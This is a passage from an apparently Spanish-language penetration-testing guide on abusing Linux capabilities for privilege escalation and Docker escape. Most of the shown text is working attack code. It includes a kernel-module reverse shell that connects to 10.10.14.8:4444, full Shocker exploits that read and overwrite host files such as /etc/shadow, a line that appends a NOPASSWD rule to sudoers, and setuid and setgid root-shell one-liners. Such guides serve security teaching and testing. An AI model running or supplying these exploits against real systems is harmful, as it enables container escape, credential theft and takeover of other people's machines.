Bounding set =cap_chown,cap_dac_override,cap_fowner,cap_fsetid,cap_kill,cap_setgid,cap_setuid,cap_setpcap,cap_net_bind_service,cap_net_raw,cap_sys_chroot,cap_sys_ptrace,cap_mknod,cap_audit_write,cap_setfcap
Securebits: 00/0x0/1'b0
 secure-noroot: no (unlocked)
 secure-no-suid-fixup: no (unlocked)
 secure-keep-caps: no (unlocked)
uid=0(root)
gid=0(root)
groups=0(root
```

Lista los **procesos** que se ejecutan en el **host** `ps -eaf`

1. Obtén la **arquitectura** `uname -m`
2. Busca un **shellcode** para la arquitectura ([https://www.exploit-db.com/exploits/41128](https://www.exploit-db.com/exploits/41128))
3. Busca un **programa** para **inyectar** el **shellcode** en la memoria de un proceso ([https://github.com/0x00pf/0x00sec_code/blob/master/mem_inject/infect.c](https://github.com/0x00pf/0x00sec_code/blob/master/mem_inject/infect.c))
4. **Modifica** el **shellcode** dentro del programa y **compílalo** `gcc inject.c -o inject`
5. **Inyéctalo** y obtén una **shell**: `./inject 299; nc 172.17.0.1 5600`

## CAP_SYS_MODULE

**[`CAP_SYS_MODULE`](https://man7.org/linux/man-pages/man7/capabilities.7.html)** permite a un proceso **cargar y descargar módulos del kernel (llamadas al sistema `init_module(2)`, `finit_module(2)` y `delete_module(2)`)**, lo que proporciona acceso directo a las operaciones fundamentales del kernel. Esta capacidad supone riesgos de seguridad críticos, porque cargar un módulo puede modificar el comportamiento del kernel y eludir los límites de aislamiento.<sup>[[6]](#references)[[14]](#references)</sup>
En un contenedor Linux ordinario con privilegios de root, esto afecta al **kernel compartido del host** y, por tanto, permite escapar directamente del contenedor. La capacidad debe estar activa en el espacio de nombres de usuario inicial, ya que la carga de módulos no está aislada por espacios de nombres. Un entorno de ejecución con kernel en espacio de usuario o aislado en una máquina virtual, como gVisor, Kata o Hyper-V, cambia cuál es el límite del kernel al que se puede acceder. La carga de módulos también puede bloquearse mediante `modules_disabled`, el bloqueo del kernel, la verificación de firmas, seccomp o un LSM.<sup>[[14]](#references)</sup>

**Ejemplo con binario**

En el siguiente ejemplo, el binario **`python`** tiene esta capacidad.

```bash
getcap -r / 2>/dev/null
/usr/bin/python2.7 = cap_sys_module+ep
```

De forma predeterminada, el comando **`modprobe`** busca archivos de lista de dependencias y de mapeo en el directorio **`/lib/modules/$(uname -r)`**.\
Para aprovechar esto, creemos una carpeta falsa **lib/modules** :

```bash
mkdir lib/modules -p
cp -a /lib/modules/5.0.0-20-generic/ lib/modules/$(uname -r)
```

A continuación, **compila el módulo del kernel (puedes encontrar dos ejemplos más abajo) y cópialo** en esta carpeta:

```bash
cp reverse-shell.ko lib/modules/$(uname -r)/
```

Por último, ejecuta el código Python necesario para cargar este módulo del kernel:

```python
import kmod
km = kmod.Kmod()
km.set_mod_dir("/path/to/fake/lib/modules/5.0.0-20-generic/")
km.modprobe("reverse-shell")
```

**Ejemplo 2 con binario**

En el siguiente ejemplo, el binario **`kmod`** tiene esta capacidad.

```bash
getcap -r / 2>/dev/null
/bin/kmod = cap_sys_module+ep
```

Lo que significa que es posible usar el comando **`insmod`** para insertar un módulo del kernel. Sigue el ejemplo de abajo para obtener una **shell inversa** aprovechando este privilegio.

**Ejemplo con entorno (escape de Docker)**

Puedes comprobar las capacidades habilitadas dentro del contenedor de Docker con:

```bash
capsh --print
Current: = cap_chown,cap_dac_override,cap_fowner,cap_fsetid,cap_kill,cap_setgid,cap_setuid,cap_setpcap,cap_net_bind_service,cap_net_raw,cap_sys_module,cap_sys_chroot,cap_mknod,cap_audit_write,cap_setfcap+ep
Bounding set =cap_chown,cap_dac_override,cap_fowner,cap_fsetid,cap_kill,cap_setgid,cap_setuid,cap_setpcap,cap_net_bind_service,cap_net_raw,cap_sys_module,cap_sys_chroot,cap_mknod,cap_audit_write,cap_setfcap
Securebits: 00/0x0/1'b0
 secure-noroot: no (unlocked)
 secure-no-suid-fixup: no (unlocked)
 secure-keep-caps: no (unlocked)
uid=0(root)
gid=0(root)
groups=0(root)
```

En la salida anterior puedes ver que la capacidad **SYS_MODULE** está habilitada.<sup>[[14]](#references)</sup>

**Crea** el **módulo del kernel** que ejecutará una shell inversa y el **Makefile** para **compilarlo** :

```c:reverse-shell.c
#include <linux/kmod.h>
#include <linux/module.h>
MODULE_LICENSE("GPL");
MODULE_AUTHOR("AttackDefense");
MODULE_DESCRIPTION("LKM reverse shell module");
MODULE_VERSION("1.0");

char* argv[] = {"/bin/bash","-c","bash -i >& /dev/tcp/10.10.14.8/4444 0>&1", NULL};
static char* envp[] = {"PATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin", NULL };

// call_usermodehelper function is used to create user mode processes from kernel space
static int __init reverse_shell_init(void) {
    return call_usermodehelper(argv[0], argv, envp, UMH_WAIT_EXEC);
}

static void __exit reverse_shell_exit(void) {
    printk(KERN_INFO "Exiting\n");
}

module_init(reverse_shell_init);
module_exit(reverse_shell_exit);
```

```bash:Makefile
obj-m +=reverse-shell.o

all:
    make -C /lib/modules/$(shell uname -r)/build M=$(PWD) modules

clean:
    make -C /lib/modules/$(shell uname -r)/build M=$(PWD) clean
```

> [!WARNING]
> El carácter en blanco antes de cada palabra de make en el Makefile **debe ser un tabulador, no espacios**!

Ejecuta `make` para compilarlo.

```bash
Make[1]: *** /lib/modules/5.10.0-kali7-amd64/build: No such file or directory.  Stop.

sudo apt update
sudo apt full-upgrade
```

Por último, inicia `nc` dentro de una shell y **carga el módulo** desde otra; capturarás la shell en el proceso de nc:

```bash
#Shell 1
nc -lvnp 4444

#Shell 2
insmod reverse-shell.ko #Launch the reverse shell
```

**El código de esta técnica se copió del laboratorio «Abusing SYS_MODULE Capability» de** [**https://www.pentesteracademy.com/**](https://www.pentesteracademy.com).<sup>[[1]](#references)</sup>

Puedes encontrar otro ejemplo de esta técnica en [https://www.cyberark.com/resources/threat-research-blog/how-i-hacked-play-with-docker-and-remotely-ran-code-on-the-host](https://www.cyberark.com/resources/threat-research-blog/how-i-hacked-play-with-docker-and-remotely-ran-code-on-the-host)

## CAP_DAC_READ_SEARCH

[**CAP_DAC_READ_SEARCH**](https://man7.org/linux/man-pages/man7/capabilities.7.html) permite a un proceso **omitir los permisos de lectura de archivos y los permisos de lectura y ejecución de directorios**. También autoriza `open_by_handle_at(2)`, que interpreta un identificador de archivo válido en relación con un descriptor de archivo de montaje del mismo sistema de archivos montado. No expone automáticamente todos los archivos fuera del espacio de nombres de montaje del proceso. Para escapar mediante identificadores de archivo también se necesita una referencia a un sistema de archivos relevante en el host, identificadores válidos o que puedan descubrirse, un sistema de archivos y una disposición de almacenamiento compatibles, y que no haya bloqueos del entorno de ejecución ni de LSM. La técnica histórica «Shocker» de Docker demostró esa combinación en ciertas configuraciones vulnerables, tal como se analiza [aquí](https://medium.com/@fun_cuddles/docker-breakout-exploit-analysis-a274fff0e6b3).<sup>[[12]](#references)[[13]](#references)[[14]](#references)</sup>
**Esto significa que puedes omitir las comprobaciones de permisos de lectura de archivos y de lectura y ejecución de directorios**.<sup>[[14]](#references)</sup>

En el caso de un **ejecutable personalizado** que tenga esta capacidad, examina qué lee y qué devuelve a quien lo invoca. Un auxiliar de análisis de archivos que acepte una ruta protegida y una longitud de prefijo elegidas por quien lo invoque y luego revele un resumen completo de ese prefijo puede actuar como un oráculo de lectura de archivos: tras recuperar los primeros `n-1` bytes, compara los resúmenes candidatos para cada posible byte siguiente con el resumen del auxiliar para la longitud `n`. Esto no depende de encontrar una colisión criptográfica ni específicamente de MD5, sino de realizar consultas repetidas con longitudes elegidas y de que los resúmenes sean visibles y deterministas. Un resumen del archivo completo sin control del prefijo no demuestra que la misma vía sea posible. Confirma que quien lo invoca puede ejecutar el auxiliar, que la capacidad de archivo se vuelve efectiva, que la ruta elegida es accesible en su espacio de nombres de montaje y que el comportamiento de entrada y salida existe realmente. No ejecutes un auxiliar privilegiado desconocido solo para probar esto durante un reconocimiento pasivo.

**Ejemplo con binario**

El binario puede leer archivos a los que tiene acceso en sus espacios de nombres. Por tanto, si un archivo como `tar` tiene esta capacidad, puede leer el archivo shadow:

```bash
cd /etc
tar -czf /tmp/shadow.tar.gz shadow #Compress show file in /tmp
cd /tmp
tar -cxf shadow.tar.gz
```

**Ejemplo con binary2**

En este caso, supongamos que el binario **`python`** tiene esta capacidad. Para enumerar los archivos raíz, puedes hacer lo siguiente:

```python
import os
for r, d, f in os.walk('/root'):
    for filename in f:
        print(filename)
```

Y para leer un archivo, puedes hacer lo siguiente:

```python
print(open("/etc/shadow", "r").read())
```

**Ejemplo en un entorno (escape de Docker)**

Puedes comprobar las capacidades habilitadas dentro del contenedor Docker mediante `capsh --print`.<sup>[[14]](#references)[[26]](#references)</sup>

```
capsh --print
Current: = cap_chown,cap_dac_override,cap_dac_read_search,cap_fowner,cap_fsetid,cap_kill,cap_setgid,cap_setuid,cap_setpcap,cap_net_bind_service,cap_net_raw,cap_sys_chroot,cap_mknod,cap_audit_write,cap_setfcap+ep
Bounding set =cap_chown,cap_dac_override,cap_dac_read_search,cap_fowner,cap_fsetid,cap_kill,cap_setgid,cap_setuid,cap_setpcap,cap_net_bind_service,cap_net_raw,cap_sys_chroot,cap_mknod,cap_audit_write,cap_setfcap
Securebits: 00/0x0/1'b0
 secure-noroot: no (unlocked)
 secure-no-suid-fixup: no (unlocked)
 secure-keep-caps: no (unlocked)
uid=0(root)
gid=0(root)
groups=0(root)
```

En la salida anterior puedes ver que la capacidad **DAC_READ_SEARCH** está habilitada. Esta omite las comprobaciones de lectura y búsqueda de DAC y permite `open_by_handle_at(2)`; por sí sola, no es una capacidad para depurar procesos.<sup>[[14]](#references)</sup>

Puedes aprender cómo funciona el siguiente exploit en [https://medium.com/@fun_cuddles/docker-breakout-exploit-analysis-a274fff0e6b3](https://medium.com/@fun_cuddles/docker-breakout-exploit-analysis-a274fff0e6b3), pero, en resumen, **CAP_DAC_READ_SEARCH** permite recorrer el sistema de archivos sin comprobaciones de permisos y permite `open_by_handle_at(2)`; esto puede exponer archivos abiertos por otros procesos cuando se puede acceder a los espacios de nombres y montajes pertinentes.<sup>[[13]](#references)[[14]](#references)</sup>

El exploit original que aprovecha estos permisos para leer archivos del host se encuentra aquí: [http://stealth.openwall.net/xSports/shocker.c](http://stealth.openwall.net/xSports/shocker.c); la siguiente es una **versión modificada que permite indicar como primer argumento el archivo que se va a leer y volcar el resultado en un archivo**.<sup>[[12]](#references)</sup>

```c
#include <stdio.h>
#include <sys/types.h>
#include <sys/stat.h>
#include <fcntl.h>
#include <errno.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <dirent.h>
#include <stdint.h>

// gcc shocker.c -o shocker
// ./socker /etc/shadow shadow #Read /etc/shadow from host and save result in shadow file in current dir

struct my_file_handle {
    unsigned int handle_bytes;
    int handle_type;
    unsigned char f_handle[8];
};

void die(const char *msg)
{
    perror(msg);
    exit(errno);
}

void dump_handle(const struct my_file_handle *h)
{
    fprintf(stderr,"[*] #=%d, %d, char nh[] = {", h->handle_bytes,
    h->handle_type);
    for (int i = 0; i < h->handle_bytes; ++i) {
        fprintf(stderr,"0x%02x", h->f_handle[i]);
        if ((i + 1) % 20 == 0)
        fprintf(stderr,"\n");
        if (i < h->handle_bytes - 1)
        fprintf(stderr,", ");
    }
    fprintf(stderr,"};\n");
}

int find_handle(int bfd, const char *path, const struct my_file_handle *ih, struct my_file_handle
*oh)
{
    int fd;
    uint32_t ino = 0;
    struct my_file_handle outh = {
    .handle_bytes = 8,
    .handle_type = 1
    };
    DIR *dir = NULL;
    struct dirent *de = NULL;
    path = strchr(path, '/');
    // recursion stops if path has been resolved
    if (!path) {
        memcpy(oh->f_handle, ih->f_handle, sizeof(oh->f_handle));
        oh->handle_type = 1;
        oh->handle_bytes = 8;
        return 1;
    }

    ++path;
    fprintf(stderr, "[*] Resolving '%s'\n", path);
    if ((fd = open_by_handle_at(bfd, (struct file_handle *)ih, O_RDONLY)) < 0)
        die("[-] open_by_handle_at");
    if ((dir = fdopendir(fd)) == NULL)
        die("[-] fdopendir");
    for (;;) {
        de = readdir(dir);
        if (!de)
        break;
        fprintf(stderr, "[*] Found %s\n", de->d_name);
        if (strncmp(de->d_name, path, strlen(de->d_name)) == 0) {
            fprintf(stderr, "[+] Match: %s ino=%d\n", de->d_name, (int)de->d_ino);
            ino = de->d_ino;
            break;
        }
    }

    fprintf(stderr, "[*] Brute forcing remaining 32bit. This can take a while...\n");
    if (de) {
        for (uint32_t i = 0; i < 0xffffffff; ++i) {
            outh.handle_bytes = 8;
            outh.handle_type = 1;
            memcpy(outh.f_handle, &ino, sizeof(ino));
            memcpy(outh.f_handle + 4, &i, sizeof(i));
            if ((i % (1<<20)) == 0)
                fprintf(stderr, "[*] (%s) Trying: 0x%08x\n", de->d_name, i);
            if (open_by_handle_at(bfd, (struct file_handle *)&outh, 0) > 0) {
                closedir(dir);
                close(fd);
                dump_handle(&outh);
                return find_handle(bfd, path, &outh, oh);
            }
        }
    }
    closedir(dir);
    close(fd);
    return 0;
}


int main(int argc,char* argv[] )
{
    char buf[0x1000];
    int fd1, fd2;
    struct my_file_handle h;
    struct my_file_handle root_h = {
        .handle_bytes = 8,
        .handle_type = 1,
        .f_handle = {0x02, 0, 0, 0, 0, 0, 0, 0}
    };

    fprintf(stderr, "[***] docker VMM-container breakout Po(C) 2014 [***]\n"
    "[***] The tea from the 90's kicks your sekurity again. [***]\n"
    "[***] If you have pending sec consulting, I'll happily [***]\n"
    "[***] forward to my friends who drink secury-tea too! [***]\n\n<enter>\n");

    read(0, buf, 1);

    // get a FS reference from something mounted in from outside
    if ((fd1 = open("/etc/hostname", O_RDONLY)) < 0)
        die("[-] open");

    if (find_handle(fd1, argv[1], &root_h, &h) <= 0)
        die("[-] Cannot find valid handle!");

    fprintf(stderr, "[!] Got a final handle!\n");
    dump_handle(&h);

    if ((fd2 = open_by_handle_at(fd1, (struct file_handle *)&h, O_RDONLY)) < 0)
        die("[-] open_by_handle");

    memset(buf, 0, sizeof(buf));
    if (read(fd2, buf, sizeof(buf) - 1) < 0)
        die("[-] read");

    printf("Success!!\n");

    FILE *fptr;
    fptr = fopen(argv[2], "w");
    fprintf(fptr,"%s", buf);
    fclose(fptr);

    close(fd2); close(fd1);

    return 0;
}
```

> [!WARNING]
> El exploit debe encontrar un puntero a algo montado en el host. El exploit original usaba el archivo /.dockerinit y esta versión modificada usa /etc/hostname. Si el exploit no funciona, quizá tengas que indicar otro archivo. Para encontrar un archivo montado en el host, ejecuta el comando mount:

![CAP SYS MODULE - CAP DAC READ SEARCH: El exploit debe encontrar un puntero a algo montado en el host. El exploit original usaba el archivo /.dockerinit y esta versión modificada usa...](<../../images/image (407) (1).png>)

**El código de esta técnica se copió del laboratorio «Abusing DAC_READ_SEARCH Capability» de** [**https://www.pentesteracademy.com/**](https://www.pentesteracademy.com).<sup>[[1]](#references)</sup>


## CAP_DAC_OVERRIDE

**Esta capacidad omite las comprobaciones de permisos de lectura y escritura de archivos y la mayoría de las comprobaciones de ejecución**; para ejecutar un archivo normal, sigue siendo necesario que esté establecido al menos un bit de ejecución. No anula un montaje de solo lectura, un estado inmutable ni una denegación de LSM.<sup>[[14]](#references)</sup>

Busca archivos que se vuelvan legibles o modificables mediante la pertenencia a un grupo privilegiado; los objetivos útiles dependen del propietario y los bits de modo del objetivo.<sup>[[14]](#references)</sup>

**Ejemplo con un binario**

En este ejemplo, vim tiene esta capacidad, así que puedes modificar cualquier archivo, como _passwd_, _sudoers_ o _shadow_:

```bash
getcap -r / 2>/dev/null
/usr/bin/vim = cap_dac_override+ep

vim /etc/sudoers #To overwrite it
```

**Ejemplo con el binario 2**

En este ejemplo, el binario **`python`** tendrá esta capacidad. Puedes usar Python para sobrescribir cualquier archivo:

```python
file=open("/etc/sudoers","a")
file.write("yourusername ALL=(ALL) NOPASSWD:ALL")
file.close()
```

**Ejemplo con entorno + CAP_DAC_READ_SEARCH (escape de Docker)**

`CAP_DAC_READ_SEARCH` permite `open_by_handle_at(2)`, pero **no** omite las comprobaciones de permisos de escritura. Para escribir mediante un identificador resuelto, también se requiere acceso de escritura para el UID/GID efectivo del sistema de archivos del proceso o mediante una ACL, o bien `CAP_DAC_OVERRIDE`. La referencia al sistema de archivos pertinente del host, los identificadores de archivo admitidos, un montaje con permisos de escritura y la política del entorno de ejecución/LSM también deben permitir la operación. Comprueba las capacidades efectivas y la identidad; ninguna de las dos capacidades por sí sola demuestra que el objetivo del host permita escritura. Consulta [capabilities(7)](https://man7.org/linux/man-pages/man7/capabilities.7.html) y [open_by_handle_at(2)](https://man7.org/linux/man-pages/man2/open_by_handle_at.2.html).<sup>[[14]](#references)[[26]](#references)</sup>

En primer lugar, lee la sección anterior, que [**abusa de la capacidad DAC_READ_SEARCH para leer archivos arbitrarios**](linux-capabilities.md#cap_dac_read_search) del host, y **compila** el exploit.\
La siguiente muestra histórica intenta abrir un archivo resuelto con `O_RDWR`; solo funciona si se cumplen las condiciones previas del sistema de archivos y de permisos de escritura:

```c
#include <stdio.h>
#include <sys/types.h>
#include <sys/stat.h>
#include <fcntl.h>
#include <errno.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <dirent.h>
#include <stdint.h>

// gcc shocker_write.c -o shocker_write
// ./shocker_write /etc/passwd passwd

struct my_file_handle {
  unsigned int handle_bytes;
  int handle_type;
  unsigned char f_handle[8];
};
void die(const char * msg) {
  perror(msg);
  exit(errno);
}
void dump_handle(const struct my_file_handle * h) {
  fprintf(stderr, "[*] #=%d, %d, char nh[] = {", h -> handle_bytes,
    h -> handle_type);
  for (int i = 0; i < h -> handle_bytes; ++i) {
    fprintf(stderr, "0x%02x", h -> f_handle[i]);
    if ((i + 1) % 20 == 0)
      fprintf(stderr, "\n");
    if (i < h -> handle_bytes - 1)
      fprintf(stderr, ", ");
  }
  fprintf(stderr, "};\n");
}
int find_handle(int bfd, const char *path, const struct my_file_handle *ih, struct my_file_handle *oh)
{
  int fd;
  uint32_t ino = 0;
  struct my_file_handle outh = {
    .handle_bytes = 8,
    .handle_type = 1
  };
  DIR * dir = NULL;
  struct dirent * de = NULL;
  path = strchr(path, '/');
  // recursion stops if path has been resolved
  if (!path) {
    memcpy(oh -> f_handle, ih -> f_handle, sizeof(oh -> f_handle));
    oh -> handle_type = 1;
    oh -> handle_bytes = 8;
    return 1;
  }
  ++path;
  fprintf(stderr, "[*] Resolving '%s'\n", path);
  if ((fd = open_by_handle_at(bfd, (struct file_handle * ) ih, O_RDONLY)) < 0)
    die("[-] open_by_handle_at");
  if ((dir = fdopendir(fd)) == NULL)
    die("[-] fdopendir");
  for (;;) {
    de = readdir(dir);
    if (!de)
      break;
    fprintf(stderr, "[*] Found %s\n", de -> d_name);
    if (strncmp(de -> d_name, path, strlen(de -> d_name)) == 0) {
      fprintf(stderr, "[+] Match: %s ino=%d\n", de -> d_name, (int) de -> d_ino);
      ino = de -> d_ino;
      break;
    }
  }
  fprintf(stderr, "[*] Brute forcing remaining 32bit. This can take a while...\n");
  if (de) {
    for (uint32_t i = 0; i < 0xffffffff; ++i) {
      outh.handle_bytes = 8;
      outh.handle_type = 1;
      memcpy(outh.f_handle, & ino, sizeof(ino));
      memcpy(outh.f_handle + 4, & i, sizeof(i));
      if ((i % (1 << 20)) == 0)
        fprintf(stderr, "[*] (%s) Trying: 0x%08x\n", de -> d_name, i);
      if (open_by_handle_at(bfd, (struct file_handle * ) & outh, 0) > 0) {
        closedir(dir);
        close(fd);
        dump_handle( & outh);
        return find_handle(bfd, path, & outh, oh);
      }
    }
  }
  closedir(dir);
  close(fd);
  return 0;
}
int main(int argc, char * argv[]) {
  char buf[0x1000];
  int fd1, fd2;
  struct my_file_handle h;
  struct my_file_handle root_h = {
    .handle_bytes = 8,
    .handle_type = 1,
    .f_handle = {
      0x02,
      0,
      0,
      0,
      0,
      0,
      0,
      0
    }
  };
  fprintf(stderr, "[***] docker VMM-container breakout Po(C) 2014 [***]\n"
    "[***] The tea from the 90's kicks your sekurity again. [***]\n"
    "[***] If you have pending sec consulting, I'll happily [***]\n"
    "[***] forward to my friends who drink secury-tea too! [***]\n\n<enter>\n");
  read(0, buf, 1);
  // get a FS reference from something mounted in from outside
  if ((fd1 = open("/etc/hostname", O_RDONLY)) < 0)
    die("[-] open");
  if (find_handle(fd1, argv[1], & root_h, & h) <= 0)
    die("[-] Cannot find valid handle!");
  fprintf(stderr, "[!] Got a final handle!\n");
  dump_handle( & h);
  if ((fd2 = open_by_handle_at(fd1, (struct file_handle * ) & h, O_RDWR)) < 0)
    die("[-] open_by_handle");
  char * line = NULL;
  size_t len = 0;
  FILE * fptr;
  ssize_t read;
  fptr = fopen(argv[2], "r");
  while ((read = getline( & line, & len, fptr)) != -1) {
    write(fd2, line, read);
  }
  printf("Success!!\n");
  close(fd2);
  close(fd1);
  return 0;
}
```

Para escapar del contenedor de Docker, podrías **descargar** los archivos `/etc/shadow` y `/etc/passwd` del host, **añadirles** un **usuario nuevo**, y usar **`shocker_write`** para sobrescribirlos. Luego, **acceder** mediante **ssh**.

**El código de esta técnica se copió del laboratorio «Abusing DAC_OVERRIDE Capability» de** [**https://www.pentesteracademy.com**](https://www.pentesteracademy.com).<sup>[[1]](#references)</sup>

## CAP_CHOWN

**Esta capacidad permite que un proceso cambie la propiedad de los archivos**.<sup>[[14]](#references)</sup>

**Ejemplo con un binario**

Supongamos que el binario **`python`** tiene esta capacidad; puedes cambiar el propietario de un archivo como **`shadow`** y, después, usar el acceso obtenido para modificarlo si los demás permisos lo permiten:

```bash
python -c 'import os;os.chown("/etc/shadow",1000,1000)'
```

O bien, con el binario **`ruby`** que tenga esta capacidad:

```bash
ruby -e 'require "fileutils"; FileUtils.chown(1000, 1000, "/etc/shadow")'
```

## CAP_FOWNER

**Esta capacidad elude las comprobaciones de propiedad en muchas operaciones con archivos, incluido el cambio de permisos**.<sup>[[14]](#references)</sup>

**Ejemplo con un binario**

Si Python tiene esta capacidad, puedes modificar los permisos del archivo shadow, **cambiar la contraseña de root** y escalar privilegios:

```bash
python -c 'import os; os.chmod("/etc/shadow", 0o666)'
```

### CAP_SETUID

**Esta capacidad permite que un proceso cambie su ID de usuario efectivo, sujeto a las reglas de credenciales y capacidades que aplica el kernel**.<sup>[[14]](#references)</sup>

**Ejemplo con un binario**

Si Python tiene esta **capacidad**, puedes abusar de ella con mucha facilidad para escalar privilegios a root:

```python
import os
os.setuid(0)
os.system("/bin/bash")
```

**Otra forma:**

```python
import os
import prctl
#add the capability to the effective set
prctl.cap_effective.setuid = True
os.setuid(0)
os.system("/bin/bash")
```

En un ejecutable **personalizado** con `CAP_SETUID` efectiva, inspecciona la ruta de código alcanzable en lugar de suponer que la capacidad por sí sola concede una shell. El texto controlado por quien llama y pasado como *cadena de formato* a [`printf`](https://man7.org/linux/man-pages/man3/printf.3.html) puede exponer o alterar la memoria del proceso; una transición de privilegios útil sigue dependiendo de una llamada vulnerable, una entrada controlable y una acción posterior a `setuid(0)`. Si esa acción inicia un programa auxiliar externo por nombre, verifica la identidad efectiva en el momento del inicio, el `PATH` real y si algún directorio anterior en la búsqueda permite que quien llama escriba y lo atraviese. Una capacidad de archivo ineficaz, `no_new_privs`, una ruta fija y confiable al programa auxiliar o una rama inalcanzable cambian el resultado. Revisa el binario o el código fuente disponible sin conexión; no ejecutes un programa auxiliar privilegiado sospechoso durante la enumeración rutinaria.

## CAP_SETGID

**Esta capacidad permite que un proceso cambie su ID de grupo efectivo, sujeto a las reglas de credenciales y capacidades que aplica el kernel**.<sup>[[14]](#references)</sup>

Hay muchos archivos que puedes **sobrescribir para escalar privilegios** ; [**aquí puedes encontrar ideas**](../processes-crontab-systemd-dbus/payloads-to-execute.md#overwriting-a-file-to-escalate-privileges).

**Ejemplo con binario**

En este caso, deberías buscar archivos interesantes que un grupo pueda leer, porque puedes suplantar la identidad de cualquier grupo:

```bash
#Find every file writable by a group
find / -perm /g=w -exec ls -lLd {} \; 2>/dev/null
#Find every file writable by a group in /etc with a maxpath of 1
find /etc -maxdepth 1 -perm /g=w -exec ls -lLd {} \; 2>/dev/null
#Find every file readable by a group in /etc with a maxpath of 1
find /etc -maxdepth 1 -perm /g=r -exec ls -lLd {} \; 2>/dev/null
```

Una vez que hayas encontrado un archivo del que puedas abusar (leyéndolo o escribiéndolo) para escalar privilegios, puedes **obtener una shell suplantando la identidad del grupo interesante** con:

```python
import os
os.setgid(42)
os.system("/bin/bash")
```

En este caso se suplantó la identidad del grupo shadow, así que puedes leer el archivo `/etc/shadow`:

```bash
cat /etc/shadow
```

### <span class="translation-source-anchor" id="combined-chain-cap_setgid--cap_chown"></span>Cadena combinada: CAP_SETGID + CAP_CHOWN

Cuando ambas capacidades están disponibles en el mismo helper, una cadena práctica es:

1. Cambia el EGID a `shadow` (u otro grupo con privilegios).
2. Usa `chown` en `/etc/shadow` para establecer tu UID conservando el grupo `shadow`.
3. Lee un hash objetivo y descífralo o úsalo para pivotar.

```python
import os

# Replace values with real IDs from `id` / `getent group shadow`
LAB_UID = 1000
SHADOW_GID = 42

os.setgid(SHADOW_GID)
os.chown("/etc/shadow", LAB_UID, SHADOW_GID)
os.system("grep '^root:' /etc/shadow > /tmp/root.hash")
```

Así se evita necesitar acceso root completo directamente y, por lo general, basta para pivotar mediante la reutilización de credenciales.

Si **docker** está instalado, podrías **suplantar la identidad** del **grupo docker** y abusar de ello para comunicarte con el [**socket de Docker** y escalar privilegios](#writable-docker-socket).

## CAP_SETFCAP

**Esta capacidad permite que un proceso establezca capacidades de archivo**.<sup>[[14]](#references)</sup>

**Ejemplo con binario**

Si Python tiene esta **capacidad**, puedes abusar de ella muy fácilmente para escalar privilegios a root:

```python:setcapability.py
import ctypes, sys

#Load needed library
#You can find which library you need to load checking the libraries of local setcap binary
# ldd /sbin/setcap
libcap = ctypes.cdll.LoadLibrary("libcap.so.2")

libcap.cap_from_text.argtypes = [ctypes.c_char_p]
libcap.cap_from_text.restype = ctypes.c_void_p
libcap.cap_set_file.argtypes = [ctypes.c_char_p,ctypes.c_void_p]

#Give setuid cap to the binary
cap = 'cap_setuid+ep'
path = sys.argv[1]
print(path)
cap_t = libcap.cap_from_text(cap)
status = libcap.cap_set_file(path,cap_t)

if(status == 0):
    print (cap + " was successfully added to " + path)
```

```bash
python setcapability.py /usr/bin/python2.7
```

> [!WARNING]
> Un conjunto de capacidades de archivo recién escrito reemplaza al conjunto anterior; si después se ejecuta el helper solo con las nuevas capacidades, es posible que ya no conserve `CAP_SETFCAP` para actualizar otro archivo.<sup>[[14]](#references)[[25]](#references)</sup>

Una vez que tengas la [capacidad SETUID](linux-capabilities.md#cap_setuid), puedes ir a su sección para ver cómo escalar privilegios.

**Ejemplo con entorno (escape de Docker)**

El conjunto de capacidades predeterminado documentado de Docker incluye **CAP_SETFCAP**, pero el conjunto real depende de la configuración del entorno de ejecución.<sup>[[19]](#references)</sup>
Puedes inspeccionar las capacidades del proceso con:

```bash
cat /proc/`pidof bash`/status | grep Cap
CapInh: 00000000a80425fb
CapPrm: 00000000a80425fb
CapEff: 00000000a80425fb
CapBnd: 00000000a80425fb
CapAmb: 0000000000000000

capsh --decode=00000000a80425fb
0x00000000a80425fb=cap_chown,cap_dac_override,cap_fowner,cap_fsetid,cap_kill,cap_setgid,cap_setuid,cap_setpcap,cap_net_bind_service,cap_net_raw,cap_sys_chroot,cap_mknod,cap_audit_write,cap_setfcap
```

Esta capacidad permite escribir capacidades de archivo, pero por sí sola no concede esas capacidades al proceso actual ni elude las reglas del archivo, del conjunto de límites de capacidades y del espacio de nombres que se aplican al ejecutar el archivo.<sup>[[14]](#references)</sup>

```bash
getcap /usr/bin/gdb
/usr/bin/gdb = cap_sys_ptrace,cap_sys_admin+eip

setcap cap_sys_admin,cap_sys_ptrace+eip /usr/bin/gdb

/usr/bin/gdb
bash: /usr/bin/gdb: Operation not permitted
```

Las capacidades permitidas del archivo están limitadas por el conjunto de límites de capacidades del proceso, y el bit effective del archivo controla si el conjunto permitido del archivo se añade al conjunto efectivo del proceso. Por eso, añadir capacidades a un archivo no hace que automáticamente todas las capacidades solicitadas puedan usarse en tiempo de ejecución.<sup>[[14]](#references)</sup>

## CAP_SYS_RAWIO

[**CAP_SYS_RAWIO**](https://man7.org/linux/man-pages/man7/capabilities.7.html) proporciona varias operaciones sensibles, incluido el acceso a `/dev/mem`, `/dev/kmem` o `/proc/kcore`, y la modificación de `mmap_min_addr`, el acceso a las llamadas al sistema `ioperm(2)` e `iopl(2)`, y varios comandos de disco. El `FIBMAP ioctl(2)` también está habilitado mediante esta capacidad, lo que ha causado problemas en el [pasado](http://lkml.iu.edu/hypermail/linux/kernel/9907.0/0132.html). Según la página del manual, esto también permite a quien la posee realizar una serie de operaciones específicas del dispositivo en otros dispositivos.<sup>[[14]](#references)</sup>

Esto puede ser útil para la **escalada de privilegios** y la **salida de un contenedor Docker**.<sup>[[14]](#references)</sup>

La capacidad por sí sola no expone una interfaz útil. Para escapar de un contenedor también se necesita un dispositivo o recurso del host accesible, permisos del cgroup de dispositivos y del sistema de archivos, y una técnica específica del hardware y del kernel. Las políticas estrictas para `/dev/mem`, el bloqueo del kernel, la virtualización, seccomp y LSM suelen eliminar las vías genéricas. Valida primero la capacidad y la exposición:

```bash
capsh --print | grep cap_sys_rawio
ls -l /dev/mem /dev/port 2>/dev/null
find /sys/bus/pci/devices -maxdepth 2 -name 'resource*' -ls 2>/dev/null
```

Si `/dev/mem` es la interfaz aprobada, un laboratorio desechable puede demostrar la divulgación de memoria de nodo entre límites leyendo y calculando el hash de un rango seleccionado a partir del mapa de hardware de ese laboratorio:

```bash
approved_physical_address=<lab-provided-decimal-address>
approved_byte_count=<lab-provided-size>
